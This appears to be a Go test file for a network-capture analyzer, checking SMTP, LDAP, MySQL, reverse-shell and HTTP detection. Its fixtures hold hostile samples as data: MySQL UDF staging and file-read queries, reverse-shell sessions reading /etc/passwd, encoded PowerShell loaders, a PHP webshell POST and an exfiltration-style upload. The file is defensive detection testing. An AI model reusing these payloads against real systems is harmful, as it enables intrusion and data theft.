package pcap

import (
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net/netip"
	"strings"
	"testing"
	"time"
)

func TestWave4_SMTPFoldedHeadersAndRFC2231(t *testing.T) {
	now := time.Date(2026, 6, 1, 9, 0, 0, 0, time.UTC)
	k := newConn("10.0.0.15", "198.51.100.25", 52100, 25)
	k.at = now

	// Split across multiple TCP segments, with RFC 5322 folded Subject/headers
	// and RFC 2231 split filename*0/filename*1, filename*0*/filename*1*, and filename*=utf-8''...
	seg1 := "EHLO mail-client.corp.local\r\n" +
		"MAIL FROM:<sender@corp.local>\r\n" +
		"RCPT TO:<archive@example.org>\r\n" +
		"DATA\r\n" +
		"From: Sender <sender@corp.local>\r\n" +
		"To: Archive <archive@example.org>\r\n" +
		"Subject: Quarterly\r\n" +
		"\tFinancial Export\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: multipart/mixed; boundary=\"==BND==\"\r\n\r\n" +
		"--==BND==\r\n" +
		"Content-Type: application/octet-stream;\r\n" +
		" name*0=\"quarterly_\";\r\n" +
		" name*1=\"ledger_2026.tar.gz\"\r\n" +
		"Content-Disposition: attachment;\r\n" +
		" filename*0=\"quarterly_\";\r\n"

	seg2 := " filename*1=\"ledger_2026.tar.gz\"\r\n\r\n" +
		"YmFzZTY0ZGF0YQ==\r\n" +
		"--==BND==\r\n" +
		"Content-Disposition: attachment;\r\n" +
		"\tfilename*=utf-8''audit%20summary%20Q2.pdf\r\n\r\n" +
		"cGRmZGF0YQ==\r\n" +
		"--==BND==\r\n" +
		"Content-Disposition: attachment;\r\n" +
		" filename*0*=utf-8'en'branch%20;\r\n" +
		" filename*1*=backup%2001.zip\r\n\r\n" +
		"emlwZGF0YQ==\r\n" +
		"--==BND==--\r\n" +
		".\r\n" +
		"QUIT\r\n"

	k.data(true, []byte(seg1))
	k.data(true, []byte(seg2))

	an := analyze(t, k.frames)
	if len(an.SMTP) != 1 {
		t.Fatalf("got %d SMTP records, want 1: %+v", len(an.SMTP), an.SMTP)
	}
	rec := an.SMTP[0]
	if rec.Subject != "Quarterly Financial Export" {
		t.Errorf("Subject = %q, want %q", rec.Subject, "Quarterly Financial Export")
	}
	wantAtt := "quarterly_ledger_2026.tar.gz,audit summary Q2.pdf,branch backup 01.zip"
	if rec.Attachment != wantAtt {
		t.Errorf("Attachment = %q, want %q", rec.Attachment, wantAtt)
	}
}

func berWrap(tag byte, content []byte) []byte {
	out := []byte{tag}
	n := len(content)
	switch {
	case n < 0x80:
		out = append(out, byte(n))
	case n <= 0xff:
		out = append(out, 0x81, byte(n))
	default:
		out = append(out, 0x82, byte(n>>8), byte(n))
	}
	return append(out, content...)
}

func berInt(v int) []byte {
	if v < 0x80 {
		return berWrap(0x02, []byte{byte(v)})
	}
	return berWrap(0x02, []byte{byte(v >> 8), byte(v)})
}

func berOctet(s string) []byte { return berWrap(0x04, []byte(s)) }
func berEnum(v byte) []byte    { return berWrap(0x0A, []byte{v}) }
func berBool(v bool) []byte {
	if v {
		return berWrap(0x01, []byte{0xff})
	}
	return berWrap(0x01, []byte{0x00})
}

func buildLDAPMsg(msgID int, opTag byte, opBody []byte) []byte {
	inner := append(berInt(msgID), berWrap(opTag, opBody)...)
	return berWrap(0x30, inner)
}

func TestWave4_LDAPDissectorBER(t *testing.T) {
	now := time.Date(2026, 6, 1, 10, 0, 0, 0, time.UTC)
	k := newConn("10.0.0.20", "10.0.0.10", 53100, 389)
	k.at = now

	// 1. BindRequest (simple) -- password must NEVER appear in LDAPRecord
	bindSimpleBody := append(berInt(3), berOctet("cn=svc_reader,dc=corp,dc=local")...)
	bindSimpleBody = append(bindSimpleBody, berWrap(0x80, []byte("PlaintextBindSecret123!"))...)
	msg1 := buildLDAPMsg(1, 0x60, bindSimpleBody)

	// 2. BindRequest (SASL GSS-SPNEGO)
	saslBody := append(berOctet("GSS-SPNEGO"), berOctet("NTLMSSP-secret-blob")...)
	bindSASLBody := append(berInt(3), berOctet("")...)
	bindSASLBody = append(bindSASLBody, berWrap(0xA3, saslBody)...)
	msg2 := buildLDAPMsg(2, 0x60, bindSASLBody)

	// 3. SearchRequest: (&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))
	eqFilter := berWrap(0xA3, append(berOctet("objectClass"), berOctet("user")...))
	extInner := append(berWrap(0x81, []byte("1.2.840.113556.1.4.803")), berWrap(0x82, []byte("userAccountControl"))...)
	extInner = append(extInner, berWrap(0x83, []byte("4194304"))...)
	extFilter := berWrap(0xA9, extInner)
	andFilter := berWrap(0xA0, append(eqFilter, extFilter...))
	attrsSeq := berWrap(0x30, append(berOctet("sAMAccountName"), berOctet("userAccountControl")...))

	var searchBody []byte
	searchBody = append(searchBody, berOctet("dc=corp,dc=local")...)
	searchBody = append(searchBody, berEnum(2)...) // wholeSubtree
	searchBody = append(searchBody, berEnum(0)...) // neverDerefAliases
	searchBody = append(searchBody, berInt(0)...)  // sizeLimit
	searchBody = append(searchBody, berInt(0)...)  // timeLimit
	searchBody = append(searchBody, berBool(false)...)
	searchBody = append(searchBody, andFilter...)
	searchBody = append(searchBody, attrsSeq...)
	msg3 := buildLDAPMsg(3, 0x63, searchBody)

	// 4. SearchRequest with present filter (servicePrincipalName=*)
	presFilter := berWrap(0x87, []byte("servicePrincipalName"))
	var searchBody2 []byte
	searchBody2 = append(searchBody2, berOctet("dc=corp,dc=local")...)
	searchBody2 = append(searchBody2, berEnum(2)...)
	searchBody2 = append(searchBody2, berEnum(0)...)
	searchBody2 = append(searchBody2, berInt(0)...)
	searchBody2 = append(searchBody2, berInt(0)...)
	searchBody2 = append(searchBody2, berBool(false)...)
	searchBody2 = append(searchBody2, presFilter...)
	searchBody2 = append(searchBody2, berWrap(0x30, berOctet("servicePrincipalName"))...)
	msg4 := buildLDAPMsg(4, 0x63, searchBody2)

	// 5. ModifyRequest targeting msDS-AllowedToActOnBehalfOfOtherIdentity & unicodePwd
	mkChange := func(attrName, val string) []byte {
		partAttr := berWrap(0x30, append(berOctet(attrName), berWrap(0x31, berOctet(val))...))
		return berWrap(0x30, append(berEnum(2), partAttr...))
	}
	changes := append(mkChange("msDS-AllowedToActOnBehalfOfOtherIdentity", "binary-sd"), mkChange("unicodePwd", "SuperSecretNewPass")...)
	modBody := append(berOctet("CN=WEB01,CN=Computers,DC=corp,DC=local"), berWrap(0x30, changes)...)
	msg5 := buildLDAPMsg(5, 0x66, modBody)

	// 6. AddRequest on Global Catalog / LDAP
	objClassAttr := berWrap(0x30, append(berOctet("objectClass"), berWrap(0x31, append(berOctet("top"), berOctet("computer")...))...))
	samAttr := berWrap(0x30, append(berOctet("sAMAccountName"), berWrap(0x31, berOctet("WKSTN99$"))...))
	addBody := append(berOctet("CN=WKSTN99,CN=Computers,DC=corp,DC=local"), berWrap(0x30, append(objClassAttr, samAttr...))...)
	msg6 := buildLDAPMsg(6, 0x68, addBody)

	// 7. DelRequest (primitive APPLICATION 10 = 0x4A)
	msg7 := buildLDAPMsg(7, 0x4A, []byte("CN=WKSTN99,CN=Computers,DC=corp,DC=local"))

	// Send msg1+msg2 together, msg3 split across two TCP segments, and msg4..msg7 together.
	k.data(true, append(msg1, msg2...))
	k.data(true, msg3[:len(msg3)/2])
	k.data(true, msg3[len(msg3)/2:])
	var rest []byte
	rest = append(rest, msg4...)
	rest = append(rest, msg5...)
	rest = append(rest, msg6...)
	rest = append(rest, msg7...)
	k.data(true, rest)

	// Also test TCP/3268 (Global Catalog)
	kGC := newConn("10.0.0.20", "10.0.0.10", 53101, 3268)
	kGC.at = now.Add(time.Second)
	kGC.data(true, msg4)

	an := analyze(t, append(k.frames, kGC.frames...))
	if len(an.LDAP) != 8 {
		t.Fatalf("got %d LDAP records, want 8: %+v", len(an.LDAP), an.LDAP)
	}

	if r := an.LDAP[0]; r.Op != "bind" || r.DN != "cn=svc_reader,dc=corp,dc=local" || r.Auth != "simple" {
		t.Errorf("unexpected bind[0]: %+v", r)
	}
	if strings.Contains(fmt.Sprintf("%+v", an.LDAP[0]), "PlaintextBindSecret123!") {
		t.Fatal("plaintext bind password leaked into LDAPRecord")
	}
	if r := an.LDAP[1]; r.Op != "bind" || r.Auth != "sasl:GSS-SPNEGO" {
		t.Errorf("unexpected bind[1]: %+v", r)
	}
	if r := an.LDAP[2]; r.Op != "search" || r.DN != "dc=corp,dc=local" || r.Scope != "sub" ||
		r.Filter != "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" ||
		strings.Join(r.Attributes, ",") != "sAMAccountName,userAccountControl" {
		t.Errorf("unexpected search[2]: %+v", r)
	}
	if r := an.LDAP[3]; r.Op != "search" || r.Filter != "(servicePrincipalName=*)" {
		t.Errorf("unexpected search[3]: %+v", r)
	}
	if r := an.LDAP[4]; r.Op != "modify" || r.DN != "CN=WEB01,CN=Computers,DC=corp,DC=local" ||
		strings.Join(r.Attributes, ",") != "msDS-AllowedToActOnBehalfOfOtherIdentity,unicodePwd" {
		t.Errorf("unexpected modify[4]: %+v", r)
	}
	if strings.Contains(fmt.Sprintf("%+v", an.LDAP[4]), "SuperSecretNewPass") {
		t.Fatal("unicodePwd value leaked into LDAPRecord")
	}
	if r := an.LDAP[5]; r.Op != "add" || r.DN != "CN=WKSTN99,CN=Computers,DC=corp,DC=local" ||
		strings.Join(r.Attributes, ",") != "objectClass=top/computer,sAMAccountName" {
		t.Errorf("unexpected add[5]: %+v", r)
	}
	if r := an.LDAP[6]; r.Op != "delete" || r.DN != "CN=WKSTN99,CN=Computers,DC=corp,DC=local" {
		t.Errorf("unexpected delete[6]: %+v", r)
	}
	if r := an.LDAP[7]; r.ServerPort != 3268 || r.Op != "search" {
		t.Errorf("unexpected GC search[7]: %+v", r)
	}
}

func buildMySQLPacket(seq byte, payload []byte) []byte {
	n := len(payload)
	hdr := []byte{byte(n), byte(n >> 8), byte(n >> 16), seq}
	return append(hdr, payload...)
}

func buildMySQLQuery(sql string) []byte {
	return buildMySQLPacket(0, append([]byte{mysqlCmdQuery}, []byte(sql)...))
}

func TestWave4_MySQLWireDissector(t *testing.T) {
	now := time.Date(2026, 6, 1, 11, 0, 0, 0, time.UTC)
	k := newConn("10.0.0.21", "10.0.0.30", 54100, 3306)
	k.at = now

	// HandshakeResponse41 (seq 1) before queries
	hs := buildMySQLPacket(1, make([]byte, 64))
	q1 := buildMySQLQuery("SELECT @@plugin_dir")
	// Large hex binary staging query (> 128 hex chars) split across two TCP segments with INTO DUMPFILE at tail
	hexBlob := "0x7f454c46" + strings.Repeat("90ab", 2000)
	q2SQL := "SELECT " + hexBlob + " INTO DUMPFILE '/usr/lib/mysql/plugin/udf_helper.so'"
	q2 := buildMySQLQuery(q2SQL)
	q3 := buildMySQLQuery("CREATE FUNCTION sys_run RETURNS INTEGER SONAME 'udf_helper.so'")
	q4 := buildMySQLQuery("SELECT LOAD_FILE('/etc/hosts') INTO OUTFILE '/tmp/hosts.txt'")
	q5 := buildMySQLQuery("SELECT table_name FROM information_schema.tables")
	q6 := buildMySQLQuery("GRANT ALL PRIVILEGES ON *.* TO 'ops'@'%' IDENTIFIED BY 'VerySecretDBPass'")

	k.data(true, append(hs, q1...))
	k.data(true, q2[:1500])
	k.data(true, q2[1500:])
	var tailPkts []byte
	tailPkts = append(tailPkts, q3...)
	tailPkts = append(tailPkts, q4...)
	tailPkts = append(tailPkts, q5...)
	tailPkts = append(tailPkts, q6...)
	k.data(true, tailPkts)

	an := analyze(t, k.frames)
	if len(an.MySQL) != 6 {
		t.Fatalf("got %d MySQL records, want 6: %+v", len(an.MySQL), an.MySQL)
	}

	if got := strings.Join(an.MySQL[0].Indicators, ","); got != "plugin_dir_probe" {
		t.Errorf("q1 indicators = %q, want plugin_dir_probe", got)
	}
	if r := an.MySQL[1]; r.Command != "COM_QUERY" || len(r.Query) > maxMySQLQueryPreview ||
		r.QueryBytes != uint64(len(q2SQL)) ||
		strings.Join(r.Indicators, ",") != "into_dumpfile,hex_binary_staging" {
		t.Errorf("unexpected q2: len=%d bytes=%d indicators=%v", len(r.Query), r.QueryBytes, r.Indicators)
	}
	if got := strings.Join(an.MySQL[2].Indicators, ","); got != "create_function_udf" {
		t.Errorf("q3 indicators = %q, want create_function_udf", got)
	}
	if got := strings.Join(an.MySQL[3].Indicators, ","); got != "into_outfile,load_file" {
		t.Errorf("q4 indicators = %q, want into_outfile,load_file", got)
	}
	if got := strings.Join(an.MySQL[4].Indicators, ","); got != "info_schema_enum" {
		t.Errorf("q5 indicators = %q, want info_schema_enum", got)
	}
	if r := an.MySQL[5]; strings.Join(r.Indicators, ",") != "user_priv_grant" || strings.Contains(r.Query, "VerySecretDBPass") {
		t.Errorf("unexpected q6: query=%q indicators=%v", r.Query, r.Indicators)
	}
}

func TestWave4_Port53And88ReverseShellVsLegitDNS(t *testing.T) {
	now := time.Date(2026, 6, 1, 12, 0, 0, 0, time.UTC)

	// 1. Reverse shell tunneling over TCP/53 -> MUST be caught!
	kShell53 := newConn("10.0.0.40", "198.51.100.53", 55100, 53)
	kShell53.at = now
	kShell53.data(true, []byte("/bin/sh: 0: can't access tty; job control turned off\nroot@app01:/# "))
	kShell53.data(false, []byte("whoami\nuname -a\ncat /etc/passwd\n"))
	kShell53.data(true, []byte("uid=0(root) gid=0(root) groups=0(root)\nLinux app01 6.1.0\nroot:x:0:0:root:/root:/bin/bash\nroot@app01:/# "))

	// 2. Legitimate 2-byte length-prefixed DNS-over-TCP on TCP/53 -> MUST NOT emit ReverseShell!
	var dnsMsg bytes.Buffer
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(0x1234))
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(0x0100))
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(1))
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(0))
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(0))
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(0))
	dnsMsg.Write([]byte{3, 'w', 'w', 'w', 7, 'e', 'x', 'a', 'm', 'p', 'l', 'e', 3, 'o', 'r', 'g', 0})
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(1))
	_ = binary.Write(&dnsMsg, binary.BigEndian, uint16(1))
	var tcpDNS bytes.Buffer
	_ = binary.Write(&tcpDNS, binary.BigEndian, uint16(dnsMsg.Len()))
	tcpDNS.Write(dnsMsg.Bytes())

	kDNS53 := newConn("10.0.0.41", "10.0.0.2", 55101, 53)
	kDNS53.at = now.Add(time.Second)
	kDNS53.data(true, tcpDNS.Bytes())

	// 3. Reverse shell tunneling over TCP/88 -> MUST be caught!
	kShell88 := newConn("10.0.0.42", "198.51.100.88", 55102, 88)
	kShell88.at = now.Add(2 * time.Second)
	kShell88.data(true, []byte("Microsoft Windows [Version 10.0.19045.4046]\r\nC:\\Users\\svc>"))
	kShell88.data(false, []byte("whoami /all\r\nipconfig /all\r\n"))
	kShell88.data(true, []byte("corp\\svc\r\nC:\\Users\\svc>"))

	var frames []frame
	frames = append(frames, kShell53.frames...)
	frames = append(frames, kDNS53.frames...)
	frames = append(frames, kShell88.frames...)

	an := analyze(t, frames)
	if len(an.DNS) != 1 || an.DNS[0].Protocol != "dns-tcp" || an.DNS[0].Name != "www.example.org" {
		t.Fatalf("expected 1 dns-tcp record, got %+v", an.DNS)
	}
	if len(an.ReverseShells) != 2 {
		t.Fatalf("got %d reverse shells, want 2 (TCP/53 + TCP/88): %+v", len(an.ReverseShells), an.ReverseShells)
	}
	if an.ReverseShells[0].ServerPort != 53 || an.ReverseShells[0].OSHint != "linux" {
		t.Errorf("unexpected TCP/53 shell: %+v", an.ReverseShells[0])
	}
	if an.ReverseShells[1].ServerPort != 88 || an.ReverseShells[1].OSHint != "windows" {
		t.Errorf("unexpected TCP/88 shell: %+v", an.ReverseShells[1])
	}
}

func TestWave4_HTTPReorderObjectsAndPOSTInspection(t *testing.T) {
	now := time.Date(2026, 6, 1, 13, 0, 0, 0, time.UTC)
	var frames []frame

	// 1. Out-of-order HTTP download with 80 segments (exceeds legacy limit 32, well within 256)
	const segCount = 80
	const segSize = 1024
	bigBody := make([]byte, segCount*segSize)
	for i := range bigBody {
		bigBody[i] = byte((i*31 + 17) & 0xff)
	}
	wantSum := sha256.Sum256(bigBody)
	wantHash := hex.EncodeToString(wantSum[:])
	fullResp := append([]byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n", len(bigBody))), bigBody...)

	kOOO := newConn("10.0.0.50", "203.0.113.10", 56001, 80)
	kOOO.at = now
	kOOO.data(true, []byte("GET /downloads/bundle.bin HTTP/1.1\r\nHost: files.example.org\r\n\r\n"))
	baseSeq := kOOO.sseq
	sendSeg := func(off, end int) {
		pkt := tcpSeg(80, 56001, baseSeq+uint32(off), kOOO.cseq, FlagACK, fullResp[off:end])
		kOOO.frames = append(kOOO.frames, frame{kOOO.at, ether(ipv4Packet("203.0.113.10", "10.0.0.50", ProtoTCP, pkt))})
		kOOO.at = kOOO.at.Add(time.Millisecond)
	}
	// Deliver segment 0 (headers + start of body), then segments 2..N out of order BEFORE segment 1 fills the gap!
	var offsets []int
	for off := 0; off < len(fullResp); off += segSize {
		offsets = append(offsets, off)
	}
	sendSeg(0, min(segSize, len(fullResp)))
	for i := len(offsets) - 1; i >= 2; i-- {
		start := offsets[i]
		end := min(start+segSize, len(fullResp))
		sendSeg(start, end)
	}
	sendSeg(offsets[1], min(offsets[1]+segSize, len(fullResp)))
	frames = append(frames, kOOO.frames...)

	// 2. Multi-KB script response (indicator past byte 8192, tested against maxRespScriptInspect = 32768)
	scriptBody := strings.Repeat("// benign comment padding line for script inspection test\n", 180) +
		"powershell -NoProfile -Command \"Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('ZWNobyBvaw=='))) \"\n"
	kScript := newConn("10.0.0.50", "203.0.113.11", 56002, 80)
	kScript.at = now.Add(time.Second)
	kScript.data(true, []byte("GET /assets/loader.ps1 HTTP/1.1\r\nHost: cdn.example.org\r\n\r\n"))
	kScript.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n%s", len(scriptBody), scriptBody)))
	frames = append(frames, kScript.frames...)

	// 3. Binary/XOR-encrypted payload masquerading as text/html with entropy < 7.35 (~7.0)
	xorBody := make([]byte, 2048)
	for i := range xorBody {
		// 128 distinct byte values across 0x00..0x1f and 0x80..0xdf -> entropy ~ 7.0, non-printable ratio ~ 1.0, invalid UTF-8
		v := byte(i % 128)
		if v >= 0x20 {
			v += 0x60
		}
		xorBody[i] = v
	}
	kXor := newConn("10.0.0.50", "203.0.113.12", 56003, 80)
	kXor.at = now.Add(2 * time.Second)
	kXor.data(true, []byte("GET /pages/index.html HTTP/1.1\r\nHost: web.example.org\r\n\r\n"))
	kXor.data(false, append([]byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n", len(xorBody))), xorBody...))
	frames = append(frames, kXor.frames...)

	// 4. Text/Base64/Script masquerading as image/png (< 4096 bytes!)
	fakePNG := "function init(){ var blob = '" + base64.StdEncoding.EncodeToString([]byte("powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA")) + "'; eval(blob); }"
	kFakeImg := newConn("10.0.0.50", "203.0.113.13", 56004, 80)
	kFakeImg.at = now.Add(3 * time.Second)
	kFakeImg.data(true, []byte("GET /img/banner.png HTTP/1.1\r\nHost: img.example.org\r\n\r\n"))
	kFakeImg.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: %d\r\n\r\n%s", len(fakePNG), fakePNG)))
	frames = append(frames, kFakeImg.frames...)

	// 5. Archive-as-EXE mismatch (7-Zip magic with .exe filename)
	sevenZip := append([]byte{'7', 'z', 0xbc, 0xaf, 0x27, 0x1c}, bytes.Repeat([]byte{0x42}, 300)...)
	kArchExe := newConn("10.0.0.50", "203.0.113.14", 56005, 80)
	kArchExe.at = now.Add(4 * time.Second)
	kArchExe.data(true, []byte("GET /bin/updater.exe HTTP/1.1\r\nHost: dl.example.org\r\n\r\n"))
	kArchExe.data(false, append([]byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n", len(sevenZip))), sevenZip...))
	frames = append(frames, kArchExe.frames...)

	// 6. Plaintext SQL dump download (>= 4096 bytes)
	sqlDump := strings.Repeat("INSERT INTO accounts (id, email) VALUES (1, 'user@corp.local');\n", 100)
	kSQL := newConn("10.0.0.50", "203.0.113.15", 56006, 80)
	kSQL.at = now.Add(5 * time.Second)
	kSQL.data(true, []byte("GET /backup/customers.sql HTTP/1.1\r\nHost: db.example.org\r\n\r\n"))
	kSQL.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: application/x-sql\r\nContent-Length: %d\r\n\r\n%s", len(sqlDump), sqlDump)))
	frames = append(frames, kSQL.frames...)

	// 7. POST with php://input + <?php system(...) + shell_exec(...) + eval(...)
	phpBody := "<?php system($_GET['cmd']); shell_exec('id'); eval($payload); ?>"
	kPHP := newConn("10.0.0.50", "203.0.113.16", 56007, 80)
	kPHP.at = now.Add(6 * time.Second)
	kPHP.data(true, []byte(fmt.Sprintf("POST /app.php?include=php://input HTTP/1.1\r\nHost: web.example.org\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n%s", len(phpBody), phpBody)))
	kPHP.data(false, []byte("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"))
	frames = append(frames, kPHP.frames...)

	// 8. Large POST (>= 64 KiB) PNG-padded binary upload
	largePNG := make([]byte, 70_000)
	copy(largePNG, []byte{0x89, 'P', 'N', 'G', 0x0d, 0x0a, 0x1a, 0x0a})
	for i := 8; i < len(largePNG); i++ {
		largePNG[i] = byte((i*73 + 19) & 0xff)
	}
	kLargePOST := newConn("10.0.0.50", "203.0.113.17", 56008, 80)
	kLargePOST.at = now.Add(7 * time.Second)
	reqHdr := fmt.Sprintf("POST /api/upload HTTP/1.1\r\nHost: exfil.example.org\r\nContent-Type: image/png\r\nContent-Length: %d\r\n\r\n", len(largePNG))
	fullPost := append([]byte(reqHdr), largePNG...)
	for off := 0; off < len(fullPost); off += 4096 {
		kLargePOST.data(true, fullPost[off:min(off+4096, len(fullPost))])
	}
	kLargePOST.data(false, []byte("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"))
	frames = append(frames, kLargePOST.frames...)

	// 9. Negative: valid UTF-8 HTML with non-ASCII chars + valid real PNG must NOT flag mismatch!
	utf8HTML := "<html><body>" + strings.Repeat("日本語テキストテスト — résumé café ", 40) + "</body></html>"
	kUTF8 := newConn("10.0.0.50", "203.0.113.18", 56009, 80)
	kUTF8.at = now.Add(8 * time.Second)
	kUTF8.data(true, []byte("GET /i18n.html HTTP/1.1\r\nHost: web.example.org\r\n\r\n"))
	kUTF8.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: %d\r\n\r\n%s", len(utf8HTML), utf8HTML)))
	frames = append(frames, kUTF8.frames...)

	realPNG := append([]byte{0x89, 'P', 'N', 'G', 0x0d, 0x0a, 0x1a, 0x0a}, bytes.Repeat([]byte{0x01, 0x02}, 100)...)
	kRealPNG := newConn("10.0.0.50", "203.0.113.19", 56010, 80)
	kRealPNG.at = now.Add(9 * time.Second)
	kRealPNG.data(true, []byte("GET /img/real.png HTTP/1.1\r\nHost: img.example.org\r\n\r\n"))
	kRealPNG.data(false, append([]byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: %d\r\n\r\n", len(realPNG))), realPNG...))
	frames = append(frames, kRealPNG.frames...)

	an := analyze(t, frames)
	if an.Stats.HTTPBroken != 0 {
		t.Fatalf("HTTPBroken = %d, want 0", an.Stats.HTTPBroken)
	}
	if len(an.HTTP) != 10 {
		t.Fatalf("got %d HTTP tx, want 10", len(an.HTTP))
	}

	// Verify 1: out-of-order 80-segment download complete with exact SHA-256
	if tx := an.HTTP[0]; !tx.Complete || tx.BodySize != uint64(len(bigBody)) || tx.BodySHA256 != wantHash {
		t.Errorf("tx0 OOO reassembly failed: complete=%v size=%d hash=%s want=%s", tx.Complete, tx.BodySize, tx.BodySHA256, wantHash)
	}

	// Verify 2: multi-KB script indicators past 4096 bytes
	if tx := an.HTTP[1]; len(tx.ScriptIndicators) == 0 || !strings.Contains(strings.Join(tx.ScriptIndicators, ","), "powershell") ||
		!strings.Contains(strings.Join(tx.ScriptIndicators, ","), "base64") {
		t.Errorf("tx1 multi-KB script indicators missing: %v", tx.ScriptIndicators)
	}

	// Verify 7: POST php://input indicators
	txPHP := an.HTTP[6]
	phpInds := strings.Join(txPHP.RequestBodyIndicators, ",")
	for _, want := range []string{"php://input", "<?php", "system(", "shell_exec(", "eval("} {
		if !strings.Contains(phpInds, want) {
			t.Errorf("txPHP RequestBodyIndicators=%q missing %q", phpInds, want)
		}
	}
	if txPHP.RequestBodyPreview != phpBody {
		t.Errorf("txPHP RequestBodyPreview=%q, want %q", txPHP.RequestBodyPreview, phpBody)
	}

	// Verify 8: large PNG POST body magic & entropy
	txLarge := an.HTTP[7]
	if txLarge.RequestBodySize != 70_000 || txLarge.RequestBodyMagic != "PNG image" || txLarge.RequestBodyEntropy < 7.0 {
		t.Errorf("txLarge unexpected: size=%d magic=%q entropy=%.3f", txLarge.RequestBodySize, txLarge.RequestBodyMagic, txLarge.RequestBodyEntropy)
	}

	// Verify extracted objects map
	byFile := map[string]ExtractedObject{}
	for _, obj := range an.Objects {
		byFile[obj.Filename] = obj
	}
	if obj, ok := byFile["index.html"]; !ok || !obj.MagicMismatch || obj.MagicType != "binary_or_xor_in_text" {
		t.Errorf("binary-in-text object wrong/missing: ok=%v obj=%+v", ok, obj)
	}
	if obj, ok := byFile["banner.png"]; !ok || !obj.MagicMismatch || obj.MagicType != "text_or_script_in_image" {
		t.Errorf("text-in-image object wrong/missing: ok=%v obj=%+v", ok, obj)
	}
	if obj, ok := byFile["updater.exe"]; !ok || !obj.MagicMismatch {
		t.Errorf("archive-as-exe object wrong/missing: ok=%v obj=%+v", ok, obj)
	}
	if obj, ok := byFile["customers.sql"]; !ok || obj.MagicType != "sql_or_data_dump" || obj.MagicMismatch {
		t.Errorf("sql dump object wrong/missing: ok=%v obj=%+v", ok, obj)
	}
	if _, bad := byFile["i18n.html"]; bad {
		t.Errorf("valid UTF-8 HTML must not be flagged as extracted object: %+v", byFile["i18n.html"])
	}
	if _, bad := byFile["real.png"]; bad {
		t.Errorf("valid PNG image must not be flagged as extracted object: %+v", byFile["real.png"])
	}
}

func TestWave4_LimitsCapLDAPAndMySQL(t *testing.T) {
	now := time.Date(2026, 6, 1, 14, 0, 0, 0, time.UTC)
	a := &analyzer{
		lim:   Limits{MaxLDAPOps: 3, MaxMySQL: 2},
		an:    &Analysis{Stats: Stats{LinkTypes: map[int]uint64{}}},
		notes: map[string]bool{},
	}
	fLDAP := &flow{conv: &Conversation{}, client: endpoint{netip.MustParseAddr("10.0.0.1"), 40000}, server: endpoint{netip.MustParseAddr("10.0.0.2"), 389}}
	delMsg := buildLDAPMsg(1, 0x4A, []byte("CN=tmp,DC=corp,DC=local"))
	for i := 0; i < 5; i++ {
		a.inspectLDAP(fLDAP, true, now, delMsg)
	}
	if len(a.an.LDAP) != 3 {
		t.Errorf("LDAP cap failed: got %d, want 3", len(a.an.LDAP))
	}

	fSQL := &flow{conv: &Conversation{}, client: endpoint{netip.MustParseAddr("10.0.0.1"), 40001}, server: endpoint{netip.MustParseAddr("10.0.0.3"), 3306}}
	q := buildMySQLQuery("SELECT 1")
	for i := 0; i < 4; i++ {
		a.inspectMySQL(fSQL, true, now, q)
	}
	if len(a.an.MySQL) != 2 {
		t.Errorf("MySQL cap failed: got %d, want 2", len(a.an.MySQL))
	}
}
